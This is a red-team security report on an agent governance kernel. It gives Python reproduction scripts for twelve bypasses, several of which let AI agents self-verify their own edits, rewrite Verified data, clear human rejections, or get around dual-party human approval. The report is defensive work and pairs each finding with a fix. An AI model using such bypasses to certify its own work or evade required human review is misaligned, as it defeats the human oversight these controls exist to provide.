# Red-Team Round 8 — Clean-Room Governance Kernel Security Assessment

- **Target:** `https://github.com/lowry77880/agent-SoT` (branch `kernel/cleanroom`, commit `eccf6ad`, cloned to `/tmp/rt8`)
- **Scope:** `kernel/decide.py`, `kernel/apply.py`, `kernel/invariants.py`, `kernel/oracle.py`, `kernel/spec.md`
- **Baseline:** All 81 existing kernel unit & red-team tests (`tests/test_kernel_*.py`) pass under `python3 -m unittest`. Every finding below is a newly discovered, independently reproduced bypass, state-integrity flaw, oracle disagreement, or unhandled crash verified directly against `kernel.decide` / `kernel.decide_batch` / `kernel.apply_event` / `kernel.oracle.check_step`.

---

## Summary Count by Severity

| Severity | Count | Findings |
|---|---:|---|
| **Critical** | **1** | F1 |
| **High** | **5** | F2, F3, F4, F5, F6 |
| **Medium** | **5** | F7, F8, F9, F10, F11 |
| **Low** | **1** | F12 |
| **Total** | **12** | *(F7 directly violates `kernel/oracle.py` INV-4 and INV-14; F10 crashes `decide_batch()`)* |

---

## Findings

### F1. Unprivileged Agent Can Rewrite Governing Data of an Already-`Verified` Entity While Keeping `status == "Verified"`
- **Severity:** Critical
- **Violated Rule / Missing Invariant:** Missing invariant on `Verified` immutability / automatic demotion (Spec Invariant 6 *Single Path to Status Changes & `Verified`* and plain engineering governance: a `Verified` entity's governing snapshot must not be silently rewritten by a `contributor` agent while retaining `status == "Verified"`).
- **Root Cause:** `RULES[("entity.revised", "domain")]` permits `agent` `contributor` principals on non-tier, non-interface domain entities. `check_invariants()` (`kernel/invariants.py:333-337`) only checks `be.get("status") != ae.get("status")`, and `kernel/invariants.py:418` only checks agent self-verification on `ae.get("status") == "Verified" and be.get("status") != "Verified"`. When an entity is *already* `Verified`, an `agent.worker` (`contributor`) can emit `entity.revised` (`status=None`) to overwrite governing `data`, `title`, `tags`, and `refs`; `apply_event()` persists the tampered data while leaving `status == "Verified"` and adding `agent.worker` to `unreviewed_actors`. Neither `invariants.py` nor `oracle.py` flags it.
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture
from kernel.oracle import check_step

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
worker = PRINCIPALS["agent.worker"]

# Human verifies spec.free
st_ver = apply_event(st, {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}, admin)

# Unprivileged contributor agent tampers with governing data on the Verified entity
ev = {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"tampered": 999}}}
dec = decide(st_ver, ev, worker)
after = apply_event(st_ver, ev, worker)
ent = after["entities"]["spec.free"]
print("decision:", dec)
print("after status/data/unreviewed_actors:", ent["status"], ent["data"], ent["unreviewed_actors"])
print("oracle:", check_step(st_ver, after, ev, worker))
```
- **Observed Result:**
  - `decision: Decision(allow=True, reasons=[])`
  - `after status/data/unreviewed_actors: Verified {'val': 10, 'tampered': 999} ['agent.worker']`
  - `oracle: []`
- **Suggested Fix:** Add an explicit after-state invariant in both `invariants.py` and `oracle.py`: any governing snapshot change (`snap_b != snap_a`) on an entity with `before.status == "Verified"` must be denied unless `before.status` is first demoted out of `"Verified"` via `status.changed` (or, if direct revision of `Verified` entities is allowed for humans, require a `token_bound` `human` `admin`/`reviewer` and demote `status` to `"Preliminary"`).

---

### F2. Python `bool`/`int`/`float` Equality (`1 == True == 1.0`, `0 == False == 0.0`) Defeats After-State Diffs: Single-Human Interface Parameter Edits, Unresolved Conflict Mutations, `competing[]` Deletion, and Silent Agent Self-Verification
- **Severity:** High
- **Violated Rule / Missing Invariant:** Spec Invariants 8 (*Dual-Party Interface Control*), 10 (*Conflict Preservation & Separate Human Resolution — append-only `competing[]` and unchanged governing `data[f]`*), and 12 (*No Agent Self-Approval or Self-Verification*).
- **Root Cause:** Python treats `1 == True == 1.0` and `0 == False == 0.0` as equal (and `in` uses `==`). Four critical comparisons rely on Python `==`/`!=`/`in` instead of type-strict JSON equality:
  1. `apply.py:107` (`after_snap != before_snap`): changing `1` to `True` (JSON `1` -> `true`) mutates persisted `e["data"]` *without* bumping `version`, updating `last_actor`, or appending to `unreviewed_actors` — letting `agent.reviewer` immediately self-verify its own mutation.
  2. `invariants.py:371` (`old_d.get(k) != new_d.get(k)` for `BOUNDARY_PROTECTED_KEYS`): a single human can mutate `interface_boundary.data.parameters` from `int` to `bool`/`float` with zero dual-party approvals.
  3. `invariants.py:398` (`val_changed = _unwrap(...) != _unwrap(...)`): an unprivileged agent can mutate a conflicted field's governing value (`1` -> `True`) without `conflict.resolved`.
  4. `invariants.py:407` (`all(item in new_comp for item in old_comp)`): an unprivileged agent can delete distinct-type entries (`1`, `1.0`, `{"v": 1}`) or duplicate entries from `competing[]`, violating strictly append-only conflict history.
- **Repro:**
```python
import copy
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
worker = PRINCIPALS["agent.worker"]
reviewer = PRINCIPALS["agent.reviewer"]

# 1. Agent mutates 1 -> True without version/unreviewed_actors update, then self-verifies
st1 = copy.deepcopy(st)
st1["entities"]["spec.free"]["data"] = {"flag": 1}
st1["entities"]["spec.free"]["last_actor"] = "human.admin"
st1["entities"]["spec.free"]["unreviewed_actors"] = []
ev1 = {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"flag": True}}}
d1 = decide(st1, ev1, reviewer)
st1_after = apply_event(st1, ev1, reviewer)
d1_ver = decide(st1_after, {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}, reviewer)
print("1. agent 1->True:", d1, "after_type:", type(st1_after["entities"]["spec.free"]["data"]["flag"]).__name__,
      "ver:", st1_after["entities"]["spec.free"]["version"], "self-verify:", d1_ver)

# 2. Single human mutates interface_boundary.data.parameters (int -> bool) with ZERO dual-party approvals
st2 = copy.deepcopy(st)
st2["entities"]["if.custody_transfer"]["data"]["parameters"] = {"limit": 1, "enabled": 0}
ev2 = {"type": "entity.revised", "subject": "if.custody_transfer", "status": None,
       "payload": {"data": {"parameters": {"limit": True, "enabled": False}}}}
d2 = decide(st2, ev2, admin)
st2_after = apply_event(st2, ev2, admin)
print("2. iface params 1->True:", d2,
      {k: (v, type(v).__name__) for k, v in st2_after["entities"]["if.custody_transfer"]["data"]["parameters"].items()})

# 3. Unprivileged agent mutates conflicted governing value (1 -> True) AND deletes 3 competing[] entries
st3 = copy.deepcopy(st)
st3["entities"]["spec.free"]["data"] = {"val": 1}
st3["entities"]["spec.free"]["field_provenance"] = {
    "val": {"kind": "conflicted", "competing": [1, 1.0, True, {"v": 1}, {"v": True}]}
}
ev3 = {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {
    "data": {"val": True},
    "field_provenance": {"val": {"kind": "conflicted", "competing": [True, {"v": True}]}},
}}
d3 = decide(st3, ev3, worker)
st3_after = apply_event(st3, ev3, worker)
print("3. conflict mutate+delete:", d3,
      "val:", st3_after["entities"]["spec.free"]["data"]["val"], type(st3_after["entities"]["spec.free"]["data"]["val"]).__name__,
      "competing:", st3_after["entities"]["spec.free"]["field_provenance"]["val"]["competing"])
```
- **Observed Result:**
  - `1. agent 1->True: Decision(allow=True, reasons=[]) after_type: bool ver: 1 self-verify: Decision(allow=True, reasons=[])`
  - `2. iface params 1->True: Decision(allow=True, reasons=[]) {'limit': (True, 'bool'), 'enabled': (False, 'bool')}`
  - `3. conflict mutate+delete: Decision(allow=True, reasons=[]) val: True bool competing: [True, {'v': True}]`
- **Suggested Fix:** Implement a recursive type-strict JSON equality helper `_strict_eq(a, b)` (checking `type(a) is type(b)` before value comparison, or comparing canonical JSON serializations) and use it for `before_snap != after_snap` in `apply.py`, `_ent_snap` / `old_d.get(k) != new_d.get(k)` / `val_changed` in `invariants.py` and `oracle.py`. For `competing[]`, enforce strict prefix/multiset append-only preservation using `_strict_eq` (`len(new_comp) >= len(old_comp)` and `all(_strict_eq(o, n) for o, n in zip(old_comp, new_comp))`).

---

### F3. Human `approval.recorded` Unconditionally Wipes `unreviewed_actors` Even on `decision="rejected"`, `decision=None`, or Stale `target_version`, Enabling Agent Self-Verification of Rejected/Unreviewed Work
- **Severity:** High
- **Violated Rule / Missing Invariant:** Spec Invariant 12 (*No Agent Self-Approval or Self-Verification (Full Author History)*: `unreviewed_actors` tracks every actor since the last `token_bound` `human` verification or approval).
- **Root Cause:** `apply.py:145-146` executes:
  ```python
  if ent and ptype == "human" and assurance == "token_bound":
      ent["unreviewed_actors"] = []
  ```
  It never checks `payload.get("decision") == "approved"` and never checks that `target_version == ent["version"]`. Consequently:
  1. When a human explicitly **rejects** an entity (`decision="rejected"`), `unreviewed_actors` is wiped to `[]`. If another agent touched the entity after `agent.reviewer` (so `last_actor != "agent.reviewer"`), `agent.reviewer` can immediately self-verify or self-approve the rejected entity.
  2. When a human records an approval for an old version (`target_version=1` while entity is at `version=3`), `unreviewed_actors` for `v3` is wiped, letting `agent.reviewer` self-verify `v3`.
- **Repro:**
```python
import copy
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
worker = PRINCIPALS["agent.worker"]
reviewer = PRINCIPALS["agent.reviewer"]

# Case 1: Human REJECTS entity -> wipes unreviewed_actors -> agent.reviewer self-verifies rejected work
st1 = apply_event(st, {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"draft": "bad"}}}, reviewer)
st1 = apply_event(st1, {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"draft": "bad2"}}}, worker)
ev_rej = {"type": "approval.recorded", "subject": "spec.free", "status": None, "payload": {"decision": "rejected"}}
d_rej = decide(st1, ev_rej, admin)
st1 = apply_event(st1, ev_rej, admin)
d_sv1 = decide(st1, {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}, reviewer)
print("1. reject wipes unrev:", d_rej, "unrev:", st1["entities"]["spec.free"]["unreviewed_actors"], "agent self-verify:", d_sv1)

# Case 2: Human approves stale v1 on v3 entity -> wipes unreviewed_actors -> agent.reviewer self-verifies v3
st2 = apply_event(st, {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"v": 2}}}, reviewer)
st2 = apply_event(st2, {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"v": 3}}}, worker)
ev_stale = {"type": "approval.recorded", "subject": "spec.free", "status": None, "payload": {"decision": "approved", "target_version": 1}}
d_stale = decide(st2, ev_stale, admin)
st2 = apply_event(st2, ev_stale, admin)
d_sv2 = decide(st2, {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}, reviewer)
print("2. stale v1 wipes v3 unrev:", d_stale, "unrev:", st2["entities"]["spec.free"]["unreviewed_actors"], "agent self-verify:", d_sv2)
```
- **Observed Result:**
  - `1. reject wipes unrev: Decision(allow=True, reasons=[]) unrev: [] agent self-verify: Decision(allow=True, reasons=[])`
  - `2. stale v1 wipes v3 unrev: Decision(allow=True, reasons=[]) unrev: [] agent self-verify: Decision(allow=True, reasons=[])`
- **Suggested Fix:** In `apply.py:145-146`, only clear `ent["unreviewed_actors"] = []` when `decision == "approved"` AND `(is_cr or tver == ent["version"])`. Enforce a closed vocabulary for `payload["decision"]` in `_validate_boundary` (e.g. `{"approved", "rejected"}`).

---

### F4. Single Human Can Override `interface_boundary` (Including `parties`, `controlled_targets`, `parameters`), Open `hold_item`s, and Conflicted Entities via `input_set.defined` + `input_set.promoted` Without Dual-Party Approval
- **Severity:** High
- **Violated Rule / Missing Invariant:** Spec Invariants 7 (*Open Holds Block Writes & Scope Is Protected*), 8 (*Dual-Party Interface Control*), and 10 (*Conflict Preservation & Separate Human Resolution*).
- **Root Cause:** `invariants.py:453-470` checks `open_holds_for(before, ov_id)` and `controlling_interfaces(before, ov_id)` for each override target `ov_id` in `input_set.defined` / `input_set.promoted`. However:
  1. `controlling_interfaces(before, "if.custody_transfer")` excludes `"if.custody_transfer"` itself (`ent.get("id") != target`), so overriding an `interface_boundary`'s `parties`, `controlled_targets`, or `parameters` requires **zero** dual-party approvals.
  2. `open_holds_for(before, "hold.thermal_relief")` only checks whether a hold's `blocks` matches `"hold.thermal_relief"` — a hold's `blocks` does not list itself, so `overrides: {"hold.thermal_relief": {"hold_status": "closed"}}` is allowed.
  3. Open conflicts on `ov_id` (`system.om_economics`) are not checked at all.
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture
from kernel.oracle import check_step

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]

ev_def = {
    "type": "input_set.defined",
    "subject": "is.override_gov",
    "status": None,
    "payload": {
        "kind": "scenario",
        "extends": "is.base",
        "overrides": {
            "if.custody_transfer": {"parties": ["Party_A"], "controlled_targets": [], "parameters": {"limit": 9999}},
            "hold.thermal_relief": {"hold_status": "closed"},
            "system.om_economics": {"om_cost": 1},
        },
    },
}
d_def = decide(st, ev_def, admin)
st1 = apply_event(st, ev_def, admin)
ev_prom = {"type": "input_set.promoted", "subject": "is.override_gov", "status": None, "payload": {}}
d_prom = decide(st1, ev_prom, admin)
st2 = apply_event(st1, ev_prom, admin)
print("defined:", d_def, "oracle:", check_step(st, st1, ev_def, admin))
print("promoted:", d_prom, "default_input_set:", st2["default_input_set"], "oracle:", check_step(st1, st2, ev_prom, admin))
```
- **Observed Result:**
  - `defined: Decision(allow=True, reasons=[]) oracle: []`
  - `promoted: Decision(allow=True, reasons=[]) default_input_set: is.override_gov oracle: []`
- **Suggested Fix:** Forbid `input_set` overrides targeting any `SPECIAL_ENTITY_KINDS` (`hold_item`, `interface_boundary`, `change_request`, `rejected_alternative`, `missing_input`) — or at minimum require dual-party approvals when `ov_id` is an `interface_boundary` and deny overrides on open `hold_item`s and entities with open conflicts. Mirror these checks in `oracle.py`.

---

### F5. Unprivileged `contributor` Agent Can Create a Store-Wide Wildcard `missing_input` via `controlled_targets`, Blocking All `Verified` Promotions and Baselines Store-Wide
- **Severity:** High
- **Violated Rule / Missing Invariant:** Spec Invariant 11 (*Creating a wildcard or unscoped `missing_input` requires a `token_bound` `human` (`admin`/`reviewer`)*).
- **Root Cause:** `decide.py:478-479` computes `pats` for `human_if_governed_or_wildcard` by concatenating `blocks + controlled_targets + scope_targets + affects`. However, `invariants.py:148` (`open_missing_inputs_for`) and `oracle.py:435` compute a `missing_input`'s effective scope solely from `blocks + affects + scope_targets`, defaulting to `["*"]` when all three are empty. By supplying `data={"missing_status": "open", "controlled_targets": ["spec.free"]}`, an unprivileged `agent.worker` (`contributor`) makes `pats` non-empty and wildcard-free (bypassing `decide.py:479`), while `invariants.py` and `oracle.py` treat the created `missing_input` as unscoped (`["*"]`), blocking every `Verified` promotion and `baseline.created` across the entire store.
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture
from kernel.oracle import check_step

st = build_challenge_fixture()
worker = PRINCIPALS["agent.worker"]
admin = PRINCIPALS["human.admin"]

ev = {
    "type": "entity.created",
    "subject": "mi.agent_wildcard",
    "status": "Preliminary",
    "payload": {
        "kind": "missing_input",
        "data": {"missing_status": "open", "controlled_targets": ["spec.free"]},
    },
}
d_create = decide(st, ev, worker)
st1 = apply_event(st, ev, worker)
d_verify = decide(st1, {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}, admin)
d_base = decide(st1, {"type": "baseline.created", "subject": "bl.1", "status": None, "payload": {"entity_versions": {"spec.free": 1}}}, admin)
print("agent create:", d_create, "oracle:", check_step(st, st1, ev, worker))
print("blocks admin Verified:", d_verify)
print("blocks admin baseline:", d_base)
```
- **Observed Result:**
  - `agent create: Decision(allow=True, reasons=[]) oracle: []`
  - `blocks admin Verified: Decision(allow=False, reasons=['verified_blocked_by_open_missing_input:spec.free:mi.agent_wildcard'])`
  - `blocks admin baseline: Decision(allow=False, reasons=['baseline_blocked_by_missing_input:spec.free:mi.agent_wildcard'])`
- **Suggested Fix:** In `decide.py:478-482`, compute `missing_input` patterns using the exact same three keys as `open_missing_inputs_for` (`blocks`, `affects`, `scope_targets`), excluding `controlled_targets`. Also add an after-state check in `invariants.py` and `oracle.py` denying `entity.created` of any `missing_input` whose effective scope contains `"*"` unless `principal` is a `token_bound` `human` (`admin`/`reviewer`).

---

### F6. `waiver.granted` Overwrites and Reopens Closed Waivers, Bypasses Open Holds on `subject`/`requirement`, and Lacks Dual-Party Interface Control
- **Severity:** High
- **Violated Rule / Missing Invariant:** Missing store-collection immutability & governance invariants (analogous to Spec Invariants 7, 8, and 15).
- **Root Cause:**
  1. `decide.py` checks immutability for `input_sets` and `baselines` (`lines 445, 449`), but has **no** check for `sid in (state.get("waivers") or {})`. `apply.py:171` unconditionally overwrites `st["waivers"][sid]`, allowing `waiver.granted` to silently reopen a closed waiver (`closed: True -> False`) and replace its `targets`.
  2. `invariants.py:488-491` only checks `open_holds_for` against `payload.get("targets")`, ignoring `subject` and `payload.get("requirement")`, so a waiver targeting a held entity via `subject` or `requirement` with empty/omitted `targets` is allowed.
  3. `invariants.py` never checks `controlling_interfaces` on `waiver.granted` targets, allowing a single human to grant waivers over dual-party-controlled entities (`system.methanol_injection`).
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]

# Close existing waiver, then overwrite/reopen it targeting an interface-controlled entity
st_closed = apply_event(st, {"type": "waiver.closed", "subject": "waiver.existing", "status": None, "payload": {}}, admin)
ev_reopen = {"type": "waiver.granted", "subject": "waiver.existing", "status": None, "payload": {"targets": ["system.methanol_injection"]}}
d_reopen = decide(st_closed, ev_reopen, admin)
st_reopen = apply_event(st_closed, ev_reopen, admin)
print("reopen closed waiver + interface target:", d_reopen, st_reopen["waivers"]["waiver.existing"])

# Grant waiver referencing a held entity in subject/requirement with no targets list
ev_held = {"type": "waiver.granted", "subject": "spec.export_pressure", "status": None, "payload": {"requirement": "spec.export_pressure"}}
print("waiver on held subject/requirement:", decide(st, ev_held, admin))
```
- **Observed Result:**
  - `reopen closed waiver + interface target: Decision(allow=True, reasons=[]) {'id': 'waiver.existing', 'targets': ['system.methanol_injection'], 'closed': False}`
  - `waiver on held subject/requirement: Decision(allow=True, reasons=[])`
- **Suggested Fix:** Reject `waiver.granted` when `sid in (state.get("waivers") or {})` (`waiver_already_exists`). Check `open_holds_for` on `sid`, `payload.get("requirement")`, and all `payload.get("targets")`. Require dual-party approvals when any waiver target is matched by a `controlling_interfaces` boundary.

---

### F7. Direct `decide()` vs `oracle.py` Disagreements: Wildcard-Hold Approvals and Agent Re-Verification Trigger Oracle Violations (Plus Oracle Blind Spots)
- **Severity:** Medium
- **Violated Rule / Missing Invariant:** Architecture requirement 4 (*Independent Oracle* must agree with `decide()`/`invariants.py`). **Directly triggers `kernel/oracle.py` `INV-4` and `INV-14`.**
- **Root Cause:**
  1. `invariants.py:433-434` skips hold checks on `approval.recorded` when `sid == "policy.authority"` and passes `exclude_self=True` (`sid == hid`). `oracle.py:311` checks `if ev_type == "approval.recorded" and _glob_match(sid, blocks):` without excluding `policy.authority` or `sid == hid`, flagging `INV-4:approval_under_open_hold` on transitions `decide()` allows.
  2. `invariants.py:418` only blocks agent self-verification when `be.get("status") != "Verified"`, whereas `oracle.py:287` blocks `status.changed` -> `"Verified"` by an unreviewed agent even when `be.get("status") == "Verified"`, flagging `INV-14:agent_self_verified`.
  3. Conversely, `oracle.py` has blind spots where it fails to catch violations enforced by `invariants.py`: inherited overrides / tier protection / dual-party control on `input_set.defined` and `input_set.promoted`; `issue.resolved` under an open hold; and `policy.updated` via a `rejected`/`closed` `change_request`.
- **Repro:**
```python
import copy
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture
from kernel.oracle import check_step

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]
admin2 = PRINCIPALS["human.admin2"]
reviewer = PRINCIPALS["agent.reviewer"]

st_w = copy.deepcopy(st)
st_w["entities"]["hold.wild"] = {
    "id": "hold.wild", "kind": "hold_item", "version": 1, "status": "Preliminary",
    "title": "Wild Hold", "tags": [], "refs": [],
    "data": {"hold_status": "open", "blocks": ["*"]},
    "field_provenance": {}, "last_seq": 21, "history": ["evt-0021"],
}

# 1. approval.recorded on policy.authority under wildcard hold
ev1 = {"type": "approval.recorded", "subject": "policy.authority", "status": None, "payload": {"decision": "approved", "payload_hash": "abc"}}
print("1. policy.authority approval:", decide(st_w, ev1, admin2), "oracle:", check_step(st_w, apply_event(st_w, ev1, admin2), ev1, admin2))

# 2. approval.recorded on hold.wild itself under wildcard hold
ev2 = {"type": "approval.recorded", "subject": "hold.wild", "status": None, "payload": {"decision": "approved"}}
print("2. hold.wild approval:", decide(st_w, ev2, admin2), "oracle:", check_step(st_w, apply_event(st_w, ev2, admin2), ev2, admin2))

# 3. agent.reviewer re-verifying already-Verified entity it edited
st_v = apply_event(st, {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}, admin)
st_v = apply_event(st_v, {"type": "entity.revised", "subject": "spec.free", "status": None, "payload": {"data": {"z": 1}}}, reviewer)
ev3 = {"type": "status.changed", "subject": "spec.free", "status": "Verified", "payload": {}}
print("3. agent re-verify:", decide(st_v, ev3, reviewer), "oracle:", check_step(st_v, apply_event(st_v, ev3, reviewer), ev3, reviewer))
```
- **Observed Result:**
  - `1. policy.authority approval: Decision(allow=True, reasons=[]) oracle: ['INV-4:approval_under_open_hold:hold.wild:policy.authority']`
  - `2. hold.wild approval: Decision(allow=True, reasons=[]) oracle: ['INV-4:approval_under_open_hold:hold.wild:hold.wild']`
  - `3. agent re-verify: Decision(allow=True, reasons=[]) oracle: ['INV-14:agent_self_verified:spec.free:agent.reviewer']`
- **Suggested Fix:** Align `invariants.py` and `oracle.py` on all three rules: (1) decide explicitly whether wildcard holds exclude `policy.authority` and `sid == hid` and enforce identically in both; (2) remove the `be.get("status") != "Verified"` loophole in `invariants.py:418` (and fix F1); (3) add the missing `input_set` (inherited overrides, tier, dual-party), `issue.resolved` hold, and `policy.updated` closed-CR checks to `oracle.py`.

---

### F8. Idempotent Non-Candidate Write Bypasses Open Hold When `data` Value Has `{"posture": "candidate", "value": ...}` Plus an Extra Key
- **Severity:** Medium
- **Violated Rule / Missing Invariant:** Spec Invariant 7 (*No other entity `t` matched by `h.data.blocks` may ... receive an idempotent non-candidate write*).
- **Root Cause:** `apply.py:17` defines `is_cand_envelope(val)` with `set(val.keys()).issubset(CANDIDATE_ALLOWED_KEYS)`, and `apply.py:21` excludes `SPECIAL_ENTITY_KINDS`. However, `invariants.py:319-323` re-implements `pure_cand` inline *without* checking `CANDIDATE_ALLOWED_KEYS` or `SPECIAL_ENTITY_KINDS`. A governing dict `{"posture": "candidate", "value": 1, "extra": 1}` is treated as a *non-candidate* by `apply_event()`, yet `invariants.py` classifies an idempotent `entity.revised` with that value as `pure_cand = True` (`changed = False`), allowing it through an open hold.
- **Repro:**
```python
import copy
from kernel import decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
worker = PRINCIPALS["agent.worker"]

st["entities"]["spec.export_pressure"]["data"] = {"x": {"posture": "candidate", "value": 1, "extra": 1}}
ev = {
    "type": "entity.revised",
    "subject": "spec.export_pressure",
    "status": None,
    "payload": {"data": {"x": {"posture": "candidate", "value": 1, "extra": 1}}},
}
print("idempotent non-candidate write under open hold:", decide(st, ev, worker))
```
- **Observed Result:**
  - `idempotent non-candidate write under open hold: Decision(allow=True, reasons=[])`
- **Suggested Fix:** Reuse `is_pure_candidate_revision` (or enforce the exact `CANDIDATE_ALLOWED_KEYS` and `be.get("kind") not in SPECIAL_ENTITY_KINDS` checks) inside `invariants.py:319-323`.

---

### F9. `baseline.created` Accepts Fabricated Future Entity Versions, Entities with Open Conflicts, and Unvalidated Non-String `input_set` References
- **Severity:** Medium
- **Violated Rule / Missing Invariant:** Spec Invariants 7 & 11 / missing baseline integrity invariants (a sealed baseline must reference actual entity versions, valid input sets, and must not seal unresolved conflicts).
- **Root Cause:** `invariants.py:471-487` only verifies `tid in b_ents` and `type(ver) is int and ver >= 1` — it never checks `ver == b_ents[tid]["version"]`. It also never checks for open conflicts on baselined entities (`system.om_economics` has an active conflict), and `_validate_boundary` never checks `payload["input_set"]` (allowing arbitrary non-string JSON values or nonexistent/held input sets).
- **Repro:**
```python
from kernel import decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]

ev = {
    "type": "baseline.created",
    "subject": "bl.bogus",
    "status": None,
    "payload": {
        "entity_versions": {"system.om_economics": 99999},
        "input_set": {"not": "even_a_string"},
    },
}
print("baseline with bogus version + open conflict + non-str input_set:", decide(st, ev, admin))
```
- **Observed Result:**
  - `baseline with bogus version + open conflict + non-str input_set: Decision(allow=True, reasons=[])`
- **Suggested Fix:** In `invariants.py` (`baseline.created`), require `ver == b_ents[tid].get("version")`, reject if any targeted entity has an open conflict in `field_provenance`, and validate `payload["input_set"]` (when present and non-`None`) as an exact `str` existing in `before["input_sets"]` whose effective overrides are not blocked by open holds/missing inputs.

---

### F10. `decide_batch()` Crashes with Unhandled `TypeError` When `state` Is Not a Mapping
- **Severity:** Medium
- **Violated Rule / Missing Invariant:** Core goal: *`decide` / `decide_batch` never crashes* (fail-closed boundary).
- **Root Cause:** In `kernel/decide.py:527-528`:
  ```python
  except Exception:
      return Decision(False, ["internal_error"]), dict(state)
  ```
  When `state` is `None` or any non-mapping/non-iterable (e.g. `123`), `dict(state)` inside the `except` handler raises an unhandled `TypeError`.
- **Repro:**
```python
from kernel import decide_batch

try:
    res = decide_batch(None, [], [])
    print("result:", res)
except Exception as exc:
    print("CRASHED:", type(exc).__name__, exc)
```
- **Observed Result:**
  - `CRASHED: TypeError 'NoneType' object is not iterable`
- **Suggested Fix:** In `decide_batch()`, return `copy.deepcopy(dict(state)) if isinstance(state, Mapping) else {}` on both the error path and the rejection path (which also fixes the shallow-copy mutation hazard of `dict(state)`).

---

### F11. `conflict.resolved` Is Permanently Unreachable on All Special Entity Kinds, Allowing an Unprivileged Agent to Permanently Poison a `change_request` or `missing_input`
- **Severity:** Medium
- **Violated Rule / Missing Invariant:** Spec Invariant 10 (*Separate Human Resolution* of open conflicts) & governance liveness.
- **Root Cause:** `RULES` (`kernel/decide.py:119`) only defines `("conflict.resolved", "domain")`; there are no rules for `("conflict.resolved", k)` for `k in SPECIAL_ENTITY_KINDS`. Because `agent.worker` (`contributor`) can create a `change_request`, `missing_input`, or `rejected_alternative` with a conflicted `field_provenance`, and `invariants.py:392-409` forbids clearing a conflict via `entity.revised`, **not even `human.admin` can ever resolve that conflict** (nor can it be verified). In addition, `collect_approvals_for_event` (`invariants.py:280`) omits `t == "conflict.resolved"` for `interface_boundary` protected keys.
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
worker = PRINCIPALS["agent.worker"]
admin = PRINCIPALS["human.admin"]

ev_cr = {
    "type": "entity.created",
    "subject": "cr.poison_conflict",
    "status": "Preliminary",
    "payload": {
        "kind": "change_request",
        "data": {"affected_targets": ["spec.free"]},
        "field_provenance": {"scope": {"kind": "conflicted", "competing": ["a", "b"]}},
    },
}
d_create = decide(st, ev_cr, worker)
st1 = apply_event(st, ev_cr, worker)
ev_res = {"type": "conflict.resolved", "subject": "cr.poison_conflict", "status": None, "payload": {"field": "scope", "value": "a"}}
d_res = decide(st1, ev_res, admin)
print("agent creates conflicted CR:", d_create)
print("human.admin tries conflict.resolved:", d_res)
```
- **Observed Result:**
  - `agent creates conflicted CR: Decision(allow=True, reasons=[])`
  - `human.admin tries conflict.resolved: Decision(allow=False, reasons=['default_deny:conflict.resolved:change_request'])`
- **Suggested Fix:** Add `("conflict.resolved", k): _p("token_bound_human", HR)` to `RULES` for all `k in SPECIAL_ENTITY_KINDS` (or forbid conflicted `field_provenance` on special entity kinds), and include `t == "conflict.resolved"` in `collect_approvals_for_event` (`invariants.py:280`) for `interface_boundary` protected keys.

---

### F12. Unvalidated Top-Level `event` Keys & Non-String / Colliding `event_id` Injection, Plus Unvalidated `approval.recorded` `decision` Vocabulary
- **Severity:** Low
- **Violated Rule / Missing Invariant:** Spec Axiom 1 (*Default Deny & Closed Vocabulary*) and Architecture 1 (*Canonical Input Boundary*).
- **Root Cause:** `_validate_boundary` enforces `ALLOWED_PAYLOAD_KEYS` on `payload`, but does not restrict top-level keys of `event` (allowing arbitrary unhashed top-level keys such as `actor`, `unknown_top_level`, etc.) and does not validate `event.get("event_id")`. `apply.py:55` executes `ev_id = str(event.get("event_id") or f"evt-{seq:04d}")`, coercing non-string JSON values (e.g. `{"spoof": 123}`) into string `event_id`s stored in `approvals`, `history`, `baselines`, `checkpoints`, and `policy_history`, and permitting duplicate `event_id`s across approvals. In addition, `payload["decision"]` in `approval.recorded` allows `None` or arbitrary strings.
- **Repro:**
```python
from kernel import apply_event, decide
from kernel.fuzz import PRINCIPALS, build_challenge_fixture

st = build_challenge_fixture()
admin = PRINCIPALS["human.admin"]

ev = {
    "type": "approval.recorded",
    "subject": "spec.free",
    "status": None,
    "event_id": {"spoof": 123},
    "actor": "forged.admin",
    "unknown_top_level": "not_in_hash",
    "payload": {"decision": None},
}
dec = decide(st, ev, admin)
after = apply_event(st, ev, admin)
print("decision:", dec)
print("stored approval:", after["approvals"][-1])
```
- **Observed Result:**
  - `decision: Decision(allow=True, reasons=[])`
